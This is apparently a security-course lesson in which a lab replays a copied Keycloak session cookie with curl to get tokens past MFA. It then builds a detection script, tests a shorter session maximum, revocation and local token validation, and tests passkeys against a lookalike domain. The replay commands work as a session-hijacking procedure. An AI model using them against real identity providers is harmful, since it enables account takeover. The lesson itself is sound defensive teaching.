# Lesson C.8: Session replay past MFA

Elective C: Attack and defense pairs · about 95 minutes · status: reviewed · facts checked 2026-11-27

## Why this matters

[Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) told the story of adversary-in-the-middle phishing: a proxy relays a real sign-in, the user completes MFA properly, and the proxy keeps a copy of the session cookie the identity provider hands back. MITRE ATT&CK files the position under Adversary-in-the-Middle, T1557, and the theft under Steal Web Session Cookie, T1539, whose description says an adversary may steal session cookies and use them to act as an authenticated user without needing credentials. Using the stolen cookie is T1550.004, Web Session Cookie.

[Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) explained that chain on made-up access records. This lesson runs the second half of it for real. A lab identity provider (IdP) with MFA switched on signs a user in. One cookie is copied out of the user's browser and replayed from another machine. You read what the IdP recorded, write a detection, and test two controls. One of them works and then quietly stops working, and finding out why is part of the lesson. Then you test the fix for the first half of the chain, a passkey, against a lookalike site name.

One thing is different from the other pairs, and you should know it before you start. In the lessons from [Persistence with scheduled tasks](C-01_persistence-with-scheduled-tasks.md) (Lesson C.1) to [Lateral movement with remote services](C-07_lateral-movement-with-remote-services.md) (Lesson C.7) the control made the attack fail. Here no setting in the lab's IdP refuses a copied cookie for being a copy. The controls shorten how long the copy works and end it on demand. That is a weaker result, and it is the honest one.

## Before you start

This lesson builds on these:

- AitM phishing, token replay and spotting a replayed session, from [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3).
- The server-side session store, absolute timeouts and session revocation, from [Sessions and logout](../10_Identity_and_access/10-03_sessions.md) (Lesson 10.3).
- JWTs, claims and what a service checks before trusting a token, from [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6).
- TOTP codes, passkeys and WebAuthn, from [Passwords, MFA and passkeys](../10_Identity_and_access/10-02_authentication.md) (Lesson 10.2).
- Linking events by a shared field, from [Searching and correlating events](../15_Detection_engineering/15-01_event-search.md) (Lesson 15.1).

Single sign-on and the authorization-code flow are [Single sign-on and federation](../10_Identity_and_access/10-05_sso.md) (Lesson 10.5). You don't need to reread it: this lesson says what each request does as it goes.

**What the lab did and did not do.** No phishing kit and no reverse proxy were used. The cookie was copied out of the browser by hand, with the browser's own developer tools, and sent to the attacker's machine. That stands in for the copy a proxy keeps, or the copy an infostealer takes ([Malware types](../12_Threats_attacks_and_threat_modeling/12-05_malware-types.md) (Lesson 12.5)). Everything after the copy is real: a real identity provider, real MFA, a real replay.

To run the lab yourself you need three machines on one host-only network, with powered-off snapshots of each: a Linux VM for the identity provider, a Windows VM with a browser for the user, and a second Linux machine for the attacker. The run used Keycloak 26.8.2 on OpenJDK 21 in an Ubuntu 24.04 VM, Edge on the Windows 11 VM, and the Kali VM, plus an authenticator app on a phone for the codes. None of it needs the lab domain. If you have no VMs, Try it Parts 1 and 2 use the run's records as supplied data in WSL.

If you switched the Windows hypervisor off to speed up VirtualBox, switch it back on and restart before Try it Parts 1 and 2, which run in WSL. The note in [Lateral movement with remote services](C-07_lateral-movement-with-remote-services.md) (Lesson C.7) (Before you start) has the command and what it costs.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Replay a copied session cookie against an identity provider with curl and say what it gave the attacker without a password or a code.
- Read an identity provider's saved events and its session list for the replay, and say which of the two shows the attacker.
- Write a detection for one session used from two addresses, and explain why a first version of it raised a false alert.
- Test a shorter session lifetime and a revocation, show what each one stops and what still works afterward, and show why a passkey refuses a lookalike site.

## Replaying a copied session cookie and the trail in the identity provider

### The problem

Northstar's staff sign in to everything through one identity provider, and every account has MFA. Last Tuesday Jordan Lee (`jlee`) reported that they had clicked a link in an email, signed in on a page that looked right, and typed their authenticator code. The page then showed them the real portal, so they thought nothing of it until the security awareness reminder on Friday. The security lead's questions are plain. If somebody kept a copy of their session, what could they do with it, for how long, and what would the identity provider's own records say?

### What the copied thing is

When Jordan signs in, the IdP creates a session in its session store ([Sessions and logout](../10_Identity_and_access/10-03_sessions.md) (Lesson 10.3)) and gives their browser cookies for the IdP's own site. The next time any application sends their browser to the IdP to sign in, the browser presents those cookies and the IdP answers "already signed in" without asking for anything. That is single sign-on working as designed.

In Keycloak the cookie that carries this is named `KEYCLOAK_IDENTITY`. This lesson calls it the **identity cookie**: the cookie an identity provider reads to decide that this browser already has a signed-in session. In the lab it was 581 characters long and it was a JWT ([Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6)). Its middle part, decoded, read:

```text
{"exp": 1795837278, "iat": 1795801278, "jti": "5eb6b252-eb7e-e1b0-00e5-6d2bc86ce692",
 "iss": "https://idp.lab.test:8443/realms/northstar", "sub": "12252729-0204-437a-b1ae-048edefa9185",
 "typ": "Serialized-ID", "sid": "GG9LtAMeZ94Q2qnNHcMPkNXY", "state_checker": "knNeNOK5vV1afGAoqQx3IV1j-NTfARdOt16wLm3O1OA"}
```

Read the claims. `sub` is Jordan's user ID. `sid` is the session's ID in the IdP's store. `iat` and `exp` are 36,000 seconds apart: ten hours, which is the default value of the realm setting Keycloak calls SSO Session Max. Now read what is missing. There is no address in it, no browser name, and nothing about a device. Nothing in the cookie says whose computer it belongs on.

Does the IdP have a setting that adds such a tie? For the browser session, the lab's version did not. Keycloak's administration guide lists the conditions a sign-in flow can test: a user's role, whether a user has a credential configured, a user attribute, whether an earlier step ran, a client scope, and which credential was used. None of them is an address or a device. The guide does describe DPoP, which binds access and refresh tokens to a key pair as [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3)'s sender-constrained tokens do, but that is for tokens an application holds, not for the browser's identity cookie.

### Worked example: the replay

The run was on November 27, 2026. Times below are UTC, as the IdP and the Linux machines print them. The identity provider answered at `https://idp.lab.test:8443` (address `192.168.56.107`) with a lab certificate. The realm was named `northstar` and held one user, `jlee`, who had to set up an authenticator app at first sign-in.

At 17:41:17, in Edge on the Windows VM (address `192.168.56.109`), Jordan signed in to the realm's Account Console with their password and a six-digit code from the phone app. Then the cookie was copied. In Edge that took a few clicks: F12, the Application panel, Cookies, the IdP's site, and the value of `KEYCLOAK_IDENTITY`. Keycloak sends this cookie with the HttpOnly flag (in a second run the same day its response header ended `Secure;HttpOnly;SameSite=None`), which keeps script running in a page from reading it. That closes one way to steal a cookie and none of the ways in this lesson: ATT&CK's description of T1539 lists cookies on disk, in the browser's memory and in network traffic, and a person at the keyboard has the developer tools. The cookie's value was pasted into a file and sent to the Kali VM (address `192.168.56.20`), where it was saved as `cookie.txt`. The identity provider's certificate file, `idp.crt`, was copied to the same folder, because the commands below tell curl to trust it.

On Kali, the attacker asks the IdP for what any application asks for when it sends a user to sign in: a one-time login code. First with no cookie, to see what a stranger gets. The request carries a PKCE challenge, a one-time secret the client makes up so that only it can redeem the code it is given. Keycloak's source sets the Account Console client's PKCE method to S256 when it creates a realm, which is why this request has one. In the second run, the same request with the cookie and no challenge got a redirect carrying `error=invalid_request` and the description `Missing parameter: code_challenge_method`, and no code.

**Linux**

```bash
# The curl options used every time: quiet, trust the lab certificate, and send the name idp.lab.test to the IdP's address
C="curl -s --cacert idp.crt --resolve idp.lab.test:8443:192.168.56.107"
# The realm's base address
B=https://idp.lab.test:8443/realms/northstar
# Make a random PKCE verifier
V=$(python3 -c "import secrets;print(secrets.token_urlsafe(48))")
# Compute its SHA-256 challenge
CH=$(python3 -c "import hashlib,base64,sys;print(base64.urlsafe_b64encode(hashlib.sha256(sys.argv[1].encode()).digest()).decode().rstrip('='))" "$V")
# The sign-in request an application would send for the Account Console
Q="client_id=account-console&redirect_uri=https%3A%2F%2Fidp.lab.test%3A8443%2Frealms%2Fnorthstar%2Faccount&response_type=code&scope=openid&code_challenge=$CH&code_challenge_method=S256"
# Ask for a login code with no cookie: save the page and print the status
$C -o nocookie.html -w "status %{http_code}\n" "$B/protocol/openid-connect/auth?$Q"
# Show the page's title
grep -o -i -m1 '<title>[^<]*' nocookie.html
```

```text
status 200
<title>Sign in to northstar
```

A stranger gets the sign-in page. Now the same request with one extra header: the copied cookie, and nothing else.

**Linux**

```bash
# Ask again, sending only the copied identity cookie; keep the response headers in hdr.txt
$C -o withcookie.html -D hdr.txt -w "status %{http_code}\n" -b "KEYCLOAK_IDENTITY=$(cat cookie.txt)" "$B/protocol/openid-connect/auth?$Q"
# Show where the IdP sends the browser next, with most of the code cut off
grep -i '^location:' hdr.txt | sed -E 's/(code=[^&]{8})[^&]*/\1.../'
```

```text
status 302
location: https://idp.lab.test:8443/realms/northstar/account?session_state=GG9LtAMeZ94Q2qnNHcMPkNXY&iss=https%3A%2F%2Fidp.lab.test%3A8443%2Frealms%2Fnorthstar&code=7ba7f494...
```

No sign-in page. The IdP answered with a redirect that carries a login code, exactly as it would for Jordan's own browser, and the session ID in it is Jordan's. The response also set a fresh set of cookies for Kali, a new identity cookie among them. The attacker then redeems the code for tokens, as the application would, and uses the access token.

**Linux**

```bash
# Pull the code out of the redirect
CODE=$(grep -i '^location:' hdr.txt | tr -d '\r' | sed -n 's/.*[?&]code=\([^&]*\).*/\1/p')
# Redeem the code and the PKCE verifier for tokens; save the answer and print the status
$C -o tok.json -w "status %{http_code}\n" -d grant_type=authorization_code -d client_id=account-console -d "redirect_uri=https://idp.lab.test:8443/realms/northstar/account" -d "code=$CODE" -d "code_verifier=$V" "$B/protocol/openid-connect/token"
# Keep the access token in a file
python3 -c "import json;open('access.txt','w').write(json.load(open('tok.json'))['access_token'])"
# Read the account as its owner would
$C -w "\nstatus %{http_code}\n" -H "Authorization: Bearer $(cat access.txt)" -H "Accept: application/json" "$B/account/?userProfileMetadata=false"
```

```text
status 200
{"id":"12252729-0204-437a-b1ae-048edefa9185","username":"jlee","firstName":"Jordan","lastName":"Lee","email":"jlee@northstar.test","emailVerified":true}
status 200
```

At 17:50:38, nine minutes after Jordan signed in, a machine that had never seen their password or their phone was reading their account as them. The token answer held an access token good for 300 seconds, a refresh token good for 1,800, and an ID token. The access token's claims named `jlee` and the same `sid`. The same replay worked again at 17:51:30. MFA was never asked for, because MFA protects the sign-in and this was not a sign-in. It was a session that already existed.

### Worked example: the trail

Where would a defender look first? Probably at the user's sessions. The Account Console's own API lists them, and the attacker's token could read that list too:

**Linux**

```bash
# Ask the Account Console's API for jlee's sessions, with the attacker's access token
$C -H "Authorization: Bearer $(cat access.txt)" -H "Accept: application/json" "$B/account/sessions/devices"
```

```text
[{"os":"Windows","osVersion":"10","device":"Other","lastAccess":1795801838,"current":true,
  "sessions":[{"id":"GG9LtAMeZ94Q2qnNHcMPkNXY","ipAddress":"192.168.56.109","started":1795801277,"lastAccess":1795801838,
               "expires":1795837277,"clients":[{"clientId":"account-console", ...}],"browser":"Edge/158.0.0","current":true}],"mobile":false}]
```

(trimmed inside `clients`) One device, Windows, Edge, address `192.168.56.109`, and it is marked as the current one. That list was requested from Kali, with curl. The administrator's view of Jordan's sessions said the same thing after the replay: one session, address `192.168.56.109`, started 17:41:17, last access 17:50:38. A session record holds the address it started from. The only trace of the attacker in it is that the last-access time moved.

The trail is in the IdP's events instead, and only because they had been switched on. Keycloak's guide says that by default it does not store events, and that an administrator has to turn on "Save events" in the realm's settings. The lab had done that when the realm was built. On the IdP, the saved events were read through the admin command-line tool. It was run from the Keycloak folder, after signing the tool in once as the administrator with `bin/kcadm.sh config credentials --server http://127.0.0.1:8080 --realm master --user labadmin`, which asks for the password at a prompt:

**Linux**

```bash
# List the realm's saved events, oldest first: time, type, source address, session ID and client
bin/kcadm.sh get events -r northstar --offset 0 --limit 200 | jq -r 'sort_by(.time) | .[] | "\(.time/1000|strftime("%H:%M:%S")) \(.type) ip=\(.ipAddress) sid=\(.sessionId) client=\(.clientId)"'
```

```text
17:40:24 LOGIN_ERROR ip=192.168.56.109 sid=null client=account-console
17:41:17 UPDATE_TOTP ip=192.168.56.109 sid=null client=account-console
17:41:17 UPDATE_CREDENTIAL ip=192.168.56.109 sid=null client=account-console
17:41:17 LOGIN ip=192.168.56.109 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
17:41:18 CODE_TO_TOKEN ip=192.168.56.109 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
17:50:38 LOGIN ip=192.168.56.20 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
17:50:38 CODE_TO_TOKEN ip=192.168.56.20 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
```

(The run's command also printed each event's details; they are left out here.) The first five lines are Jordan: one mistyped password, the authenticator app being set up, then the sign-in and their browser redeeming its code. The last two are the replay. The IdP wrote a `LOGIN` event for it, with the same session ID and a different address. An event called `LOGIN` did not mean anybody logged in. It means the IdP issued a login code, and it does that for a cookie as readily as for a password.

Two things about these events shaped the rest of the lab. The saved events carry an address but no browser name, so "same session, different browser" cannot be asked of this log, only "same session, different address". And of the 102 event types the realm saved by default, `REFRESH_TOKEN` was not one, so an attacker who only refreshed tokens would have left no saved event at all until the lab added that type. The second run tried exactly that after the type was on: one replay, then three refreshes from Kali twenty seconds apart with no cookie sent. Each returned new tokens, and each was saved as a `REFRESH_TOKEN` event with Kali's address.

### Check your understanding

1. The replay sent no password and no code. Why did the identity provider not ask for either?
2. After the replay, where did the attacker's address appear, and where did it not?
3. The cookie's `exp` claim was ten hours after `iat`. What does that number come from, and what is missing from the cookie that would tie it to Jordan's computer?

## Detecting a session used from two addresses and ending it

### The problem

The IdP can't refuse the cookie for being a copy. So the defender has two jobs left. See the replay quickly, from the one record that shows it. Then end it, and know exactly what "end" covers. Both turned out to have a trap in them.

### A detection on the session's home address

The idea comes straight from [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3): one session ID used from more than one place. The first version of the lab's detector tried to be clever about which place is the right one. Jordan's sign-in event carried a detail, `credential_type: otp`, that the replay's events did not have. So version 1 said: a session's rightful address is the address of the `LOGIN` that proved who the user was, the one with a `credential_type`.

On the events of the attack, it was right. It printed `ok` for `192.168.56.109`, including a later moment when Jordan's own browser re-entered with its cookie, and `ALERT` for `192.168.56.20`. Then it was run over the whole session's events, which by then included three more ordinary sign-ins by Jordan, and it printed this for one of them:

```text
session -zuv1kmgtiSWYPCKd8HI1CWb home UNKNOWN (signed in with -)
  ALERT session used from another address: 192.168.56.109 first=18:15:44 last=18:15:45 CODE_TO_TOKEN x1, LOGIN x1
```

A false alert, on a normal sign-in with a password and a phone code. Why? Listing every `LOGIN` event with the detail the rule depended on showed it:

```text
17:41:17 ip=192.168.56.109 sid=GG9LtAMe credential_type=otp required_action=CONFIGURE_TOTP
17:50:38 ip=192.168.56.20 sid=GG9LtAMe credential_type=null required_action=null
17:59:11 ip=192.168.56.109 sid=GG9LtAMe credential_type=null required_action=null
18:08:16 ip=192.168.56.109 sid=xNosqJY1 credential_type=null required_action=null
18:12:47 ip=192.168.56.109 sid=tk-2xXqu credential_type=webauthn required_action=null
18:15:44 ip=192.168.56.109 sid=-zuv1kmg credential_type=null required_action=null
```

(six of fourteen lines, with one column left out) The 18:08:16 and 18:15:44 events are Jordan signing in with their password and a code, and neither has a `credential_type`. In this run the detail appeared when a sign-in finished a required action, such as setting up the authenticator app, or used a security key. The first sign-in had it only because it was Jordan's first. Keycloak's source agrees with what the run showed: the detail is written by the required actions (setting up an authenticator, updating a password, registering a key) and by the security-key step, not by the password form or the code form. The rule had been built on one example.

Version 2 depends on less. A session's **home address** is the address of its first saved event, the sign-in that created it. Any later use of that session from another address is the alert:

**Linux**

```bash
# Write replay.py: for each session, the first event's address is home; use from any other address is an alert
cat > replay.py <<'EOF2'
import json, sys, time
events = sorted(json.load(open(sys.argv[1])), key=lambda e: e['time'])
home, seen = {}, {}
for e in events:
    sid, ip = e.get('sessionId'), e.get('ipAddress')
    # only events that use a session: a login code issued, a code redeemed, a token refreshed
    if not sid or e['type'] not in ('LOGIN', 'CODE_TO_TOKEN', 'REFRESH_TOKEN'):
        continue
    home.setdefault(sid, ip)
    seen.setdefault(sid, {}).setdefault(ip, []).append(e)
t = lambda e: time.strftime('%H:%M:%S', time.gmtime(e['time'] / 1000))
alerts = 0
for sid, by_ip in seen.items():
    print('session %s home %s' % (sid, home[sid]))
    for ip, ev in by_ip.items():
        kinds = ', '.join('%s x%d' % (k, sum(1 for x in ev if x['type'] == k)) for k in sorted({x['type'] for x in ev}))
        bad = ip != home[sid]
        alerts += bad
        print('  %s %s first=%s last=%s %s' % ('ALERT session used from another address:' if bad else 'ok   ', ip, t(ev[0]), t(ev[-1]), kinds))
print('alerts: %d' % alerts)
EOF2
# Save the realm's events to a file
bin/kcadm.sh get events -r northstar --offset 0 --limit 500 > events-final.json
# Run the detector on them
python3 replay.py events-final.json
```

Over all 45 events the run saved, it printed:

```text
session GG9LtAMeZ94Q2qnNHcMPkNXY home 192.168.56.109
  ok    192.168.56.109 first=17:41:17 last=17:59:12 CODE_TO_TOKEN x2, LOGIN x2
  ALERT session used from another address: 192.168.56.20 first=17:50:38 last=18:01:46 CODE_TO_TOKEN x6, LOGIN x6
session xNosqJY18qs3KFSO5BgAP8_q home 192.168.56.109
  ok    192.168.56.109 first=18:08:16 last=18:12:01 CODE_TO_TOKEN x4, LOGIN x4
session tk-2xXquRdrRrmrIEjQqGe1v home 192.168.56.109
  ok    192.168.56.109 first=18:12:47 last=18:12:47 CODE_TO_TOKEN x1, LOGIN x1
session -zuv1kmgtiSWYPCKd8HI1CWb home 192.168.56.109
  ok    192.168.56.109 first=18:15:44 last=18:15:45 CODE_TO_TOKEN x1, LOGIN x1
alerts: 1
```

Four sessions, one alert, the right one. Be clear about what the rule assumes. It trusts the first event, so a session whose very first sign-in came through an attacker's proxy has the attacker's address as home and never alerts. It treats an address change as hostile, and [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) already warned that a laptop moving from office Wi-Fi to a phone hotspot changes address too. And it can't see an attacker behind the same address as the user. It is a tripwire, not a verdict.

### The control, first attempt: a shorter session maximum

ATT&CK's mitigations for stolen session cookies include shortening how long cookies stay valid, so a stolen one is worth less. In Keycloak the absolute timeout of [Sessions and logout](../10_Identity_and_access/10-03_sessions.md) (Lesson 10.3) is the realm setting SSO Session Max, which the guide describes as the maximum time before a user session expires. The realm had the default, 36,000 seconds. Before changing it, the check that comes first: what does a shorter value cost the people who are not attackers? Every user signs in again, with MFA, each time it runs out. That is the price, and it is why the lab tried the value on a realm with one user first.

At 17:51:44 the maximum was set to 900 seconds. Jordan's session had started at 17:41:17, so its limit became 17:56:17.

**Linux**

```bash
# Set the realm's session maximum to 15 minutes
bin/kcadm.sh update realms/northstar -s ssoSessionMaxLifespan=900
```

The change reached the session that already existed. A replay three seconds later still worked, but the tokens it was given now ran out with the session: both the access token and the refresh token said 270 seconds, where before they had said 300 and 1,800. A replay at 17:55:02 worked. Then, at 17:56:19, two seconds past the limit:

```text
== 2. with the copied KEYCLOAK_IDENTITY cookie only
status 200
location: 
NO CODE: replay refused
<title>Sign in to northstar
```

(This is the run's own script speaking: it printed the status, the empty redirect, its verdict and the page title. If you repeat the lesson's blocks at this point instead, the second one prints `status 200` and an empty line, and the third prints `status 400` and a Python `KeyError`, because there is no code to redeem. It also empties `access.txt` before it fails, so copy any token you want to test afterward to another file first.) The same cookie now got the sign-in page a stranger gets. The cookie's own `exp` still said ten hours, which shows that the claim inside the cookie was not what decided: the IdP checked its own record of the session against its own setting. The tokens Kali already held were refused as well. An access token issued at 17:51:30, with eleven seconds left by its own `exp`, got `401` from the account API, and its refresh token got `invalid_grant` with the description "Session not active".

One more look at the trail, because it changed. The refused replay left no saved event. Nor did it leave a line in the server log at the default level: in the second run, with the logger `org.keycloak.services.managers` switched to debug, the refused cookie wrote one line, `DEBUG [org.keycloak.services.managers.AuthenticationManager] No user session`. The refused token calls left no saved event either; at that point they appeared only in the server's log file, as warnings:

```text
17:56:20,093 WARN  [org.keycloak.events] type="USER_INFO_REQUEST_ERROR", clientId="account-console", sessionId="GG9LtAMeZ94Q2qnNHcMPkNXY", ipAddress="192.168.56.20", ...
17:56:20,112 WARN  [org.keycloak.events] type="REFRESH_TOKEN_ERROR", clientId="account-console", sessionId="GG9LtAMeZ94Q2qnNHcMPkNXY", ipAddress="192.168.56.20", error="invalid_token", ...
```

(trimmed) An attacker whose stolen session has just died is worth knowing about. In this lab that signal was in a log file, not in the events an administrator would search, until `REFRESH_TOKEN_ERROR` was added to the saved types.

So far the control held. To test revocation separately, the maximum was put back to 36,000 at 17:58:23. What happened next was not planned. At 17:59:11 Jordan pressed F5 in Edge, expecting the sign-in page, and the Account Console simply reloaded. The events showed why:

```text
17:59:11 LOGIN ip=192.168.56.109 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
17:59:12 CODE_TO_TOKEN ip=192.168.56.109 sid=GG9LtAMeZ94Q2qnNHcMPkNXY client=account-console
```

The same session ID, started at 17:41:17, refused at 17:56:19, was accepted again. And at 18:01:46 the first cookie, the one copied before any of this, worked from Kali again: status 302, tokens, `jlee`'s account. The session had never been deleted. Running past the maximum is a test the IdP makes each time the cookie is presented, against the setting as it is at that moment. When the setting was raised, the old session passed the test again. The administrator's tool had still listed one session for Jordan at 17:58, between the refusal and the return.

How long does that window stay open?

A second run the same day timed it. The first part repeated: the cookie was refused one second past a 900-second limit and accepted again 43 seconds later, once the maximum had been raised.

Then two things ended a session without anyone revoking it. When the maximum was lowered again and the stale cookie was presented once more, the server's debug log said `Logging out: jlee` with the session ID, and raising the maximum afterward did not bring the session back. And a third session, which nothing touched after it expired, was removed by the server's own cleanup 4 minutes 14 seconds past its limit.

Keycloak's source explains the number: the cleanup runs every 180 seconds and removes a session once it is 180 seconds past its limit, so between three and six minutes. Why the first refusal left the session in place and a later one removed it, the run did not establish.

One more thing it showed: while the maximum was low, the administrator's session list was empty for a session that was still stored, so that list is not a test of deletion.

What does that mean outside a lab? A shorter lifetime limits how long a stolen cookie works. It does not end the session at that moment: for the next few minutes the record is still there, and relaxing the setting revives it. If you shorten the maximum during an incident and relax it soon after, sessions you believed were dead may not be. Ending a session is a different act.

### The control that ends it: revocation

Session revocation ([Sessions and logout](../10_Identity_and_access/10-03_sessions.md) (Lesson 10.3)) deletes the server-side record. Keycloak's admin tool does it for one session by ID. The two IDs in the block are this run's: the session ID is the `sid` in the cookie and in the events, and the user ID is the cookie's `sub`. With an ID that does not exist, the tool answers `Resource not found`.

**Linux**

```bash
# Delete jlee's session from the identity provider's session store
bin/kcadm.sh delete sessions/GG9LtAMeZ94Q2qnNHcMPkNXY -r northstar
# Count the sessions she has left
bin/kcadm.sh get users/12252729-0204-437a-b1ae-048edefa9185/sessions -r northstar | jq length
```

```text
0
```

The delete ran at 18:01:49. Two seconds later the replay got the sign-in page and no code. The access token Kali had been given three seconds before the delete got `401` from the account API and from the userinfo endpoint, and its refresh token got "Session not active". With the error type now saved, the attacker's failure was in the events this time:

```text
18:01:51 REFRESH_TOKEN_ERROR ip=192.168.56.20 sid=GG9LtAMeZ94Q2qnNHcMPkNXY err=invalid_token
```

The cost fell on Jordan, as it should: at 18:07:38 their own browser's token refresh failed with the same error, their next page load showed the sign-in page, and at 18:08:16 they signed in again with their password and a code and got a new session with a new ID. [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3)'s response steps said to revoke the session and make the user sign in again. This is what that looks like in the log.

### Worked example: what still works

Was the attacker's access token dead after the revocation? At the IdP's own endpoints, yes. But [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6) described how most services check a token: verify the signature with the issuer's public key, check `exp`, and never call the issuer at all. This lesson calls that **local token validation**: deciding whether to trust a token from the token alone, without asking its issuer whether the session behind it still exists. The next block does what such a service does. In the run it was used on Kali, three seconds after the revocation. The script reads the token from a file named `access-` plus a tag: the run had copied the token it was given just before the revocation with `cp access.txt access-run6.txt`.

**Linux**

```bash
# Fetch the realm's published signing keys, as any service that trusts this IdP does
$C https://idp.lab.test:8443/realms/northstar/protocol/openid-connect/certs > jwks.json
# Write verify.py: check a saved token's signature against the realm's key with openssl, then its expiry; no call to the IdP about the session
cat > verify.py <<'EOF2'
import json,base64,subprocess,sys,time
tag=sys.argv[1]
tok=open('access-%s.txt'%tag).read().strip(); h,p,s=tok.split('.')
b=lambda x: base64.urlsafe_b64decode(x+'='*(-len(x)%4))
hd=json.loads(b(h)); pl=json.loads(b(p))
key=[k for k in json.load(open('jwks.json'))['keys'] if k['kid']==hd['kid']][0]
open('realm.pem','w').write('-----BEGIN CERTIFICATE-----\n'+key['x5c'][0]+'\n-----END CERTIFICATE-----\n')
subprocess.run('openssl x509 -in realm.pem -pubkey -noout > realm.pub',shell=True,check=True)
open('tok.sig','wb').write(b(s)); open('tok.in','w').write(h+'.'+p)
r=subprocess.run(['openssl','dgst','-sha256','-verify','realm.pub','-signature','tok.sig','tok.in'],capture_output=True,text=True)
now=time.time()
print('token',tag,'alg',hd['alg'],'kid',hd['kid'][:8],'| signature:',r.stdout.strip() or r.stderr.strip())
print('user',pl.get('preferred_username'),'sid',pl.get('sid'),'| exp',time.strftime('%H:%M:%S',time.gmtime(pl['exp'])),'now',time.strftime('%H:%M:%S',time.gmtime(now)),'| seconds left',int(pl['exp']-now))
print('OFFLINE VERDICT:', 'ACCEPT' if 'OK' in r.stdout and pl['exp']>now else 'REJECT')
EOF2
# Run the check on the access token issued just before the revocation, which the run had saved as access-run6.txt
python3 verify.py run6
```

```text
token run6 alg RS256 kid k1QLJf2b | signature: Verified OK
user jlee sid GG9LtAMeZ94Q2qnNHcMPkNXY | exp 18:06:46 now 18:01:52 | seconds left 293
OFFLINE VERDICT: ACCEPT
```

The script takes the token apart as [Tokens and JWTs](../10_Identity_and_access/10-06_tokens.md) (Lesson 10.6) did: header, payload, signature. It finds the realm's key whose `kid` matches the header, writes the key's certificate to a file, has `openssl` verify the RS256 signature over the first two parts, and compares `exp` with the clock. The signature is valid and the token has not expired, because revoking a session does not reach into tokens that were already handed out. Keycloak's guide says as much about signing out every session in a realm: outstanding access tokens are not revoked and have to expire naturally. So a service that validates tokens locally would have gone on accepting this one for 293 more seconds. The lab had no such service; the check stands in for one. This is the reason the access token's lifetime is short, and the reason a revocation is not finished until that lifetime has passed.

The picture lays the run so far on one time line: what Jordan's browser did, what the attacker's copy did, and what state the session was in at the identity provider.

![One session's life in the identity provider, from the lab run of November 27, 2026, times in UTC. Top lane, jlee's browser at 192.168.56.109: at 17:41:17 they sign in with their password and a phone code and the session starts; at 17:59:11 their page reload is accepted with no new sign-in; at 18:07:38 their token refresh fails; at 18:08:16 they sign in again and get a new session. Bottom lane, the attacker at 192.168.56.20 with a copy of the identity cookie: replays work at 17:50:38, 17:51:30 and 17:55:02; a replay at 17:56:19 is refused; the same first cookie works again at 18:01:46; a replay at 18:01:51 is refused. Between the lanes, the session's state: valid from 17:41:17; at 17:51:44 the realm's session maximum is cut from 36,000 to 900 seconds, so the session is past its limit from 17:56:17 and is refused but not deleted; at 17:58:23 the maximum is put back to 36,000 and the same session is valid again; at 18:01:49 an administrator deletes the session and it is gone. One access token issued at 18:01:46 still passes an offline signature and expiry check until 18:06:46, 293 seconds after the deletion was checked](assets/c-08-session-life.svg)

### Stopping the capture: a key bound to the site's name

Everything above is about the second half of the chain. The first half, the capture, is where [Session theft and network interception](../12_Threats_attacks_and_threat_modeling/12-03_session-theft.md) (Lesson 12.3) said a passkey helps: the browser only uses it on the site it was made for. The lab tested that without a proxy. The Windows VM's hosts file gave the IdP a second name, `idp-login.lab.test`, on the same address with the same certificate. To the browser, that is a different site that looks identical, which is what a phishing proxy's domain is.

In Keycloak, the realm's WebAuthn policy was given the IdP's real name, and the security-key step in the sign-in flow was switched from disabled to an alternative beside the code. The policy setting is the **relying party ID**: the site name a passkey is created for, which the browser compares with the page's own address before it will create or use the key.

**Linux**

```bash
# Pin the relying party ID to the identity provider's real name
bin/kcadm.sh update realms/northstar -s webAuthnPolicyRpId=idp.lab.test -s webAuthnPolicyRpEntityName=northstar
```

Jordan registered a security key named `lab-key`. The lab had no hardware key, so the key was Edge's virtual authenticator, a test device in the developer tools' WebAuthn panel. It exists only while the developer tools are open on that tab: the first try, with them closed, brought up a Windows prompt asking for a USB key, and canceling it logged `NotAllowedError`.

At the real name, the key worked. At 18:12:47 the IdP saved a `LOGIN` with `credential_type: webauthn`, and no phone code was typed. Then, in the same tab, the same sign-in at the lookalike name. The password was accepted, because a password does not care where it is typed. The key step showed "Passkey Error. A security error occurred during the Passkey operation. Please ensure you are on the correct site and try again." The IdP's event recorded the browser's own words:

```text
18:14:22 LOGIN_ERROR error=not_allowed credential_type=webauthn web_authn_authentication_error=webauthn-error-api-security
  redirect_uri=https://idp-login.lab.test:8443/realms/northstar/account
  detail: SecurityError: The relying party ID is not a registrable domain suffix of, nor equal to the current domain.
```

(the event's JSON, laid out as lines and trimmed) The browser refused before the key was ever asked to sign anything. A proxy on that name would have had nothing to relay.

Under the error was a button, "Try Another Way". It offered the authenticator app. Jordan typed a phone code, and at 18:15:44 the lookalike name let them in: a `LOGIN` and a session, with the lookalike's address in the event's `redirect_uri`. The key refused the wrong site, and the code did not care, exactly as the password had not. A passkey stops the capture only for accounts that cannot fall back to something a proxy can relay.

### Check your understanding

4. Version 1 of the detector alerted on an ordinary sign-in. What had it assumed, and what in the events showed the assumption was wrong?
5. The cookie was refused at 17:56:19 and accepted again at 17:59:11 with nothing done to the session. What changed, and what does that tell you about a lifetime limit?
6. After the revocation, the attacker's access token was refused by the IdP and accepted by the offline check. Which is right, and for how long does the difference last?

## Common mistakes

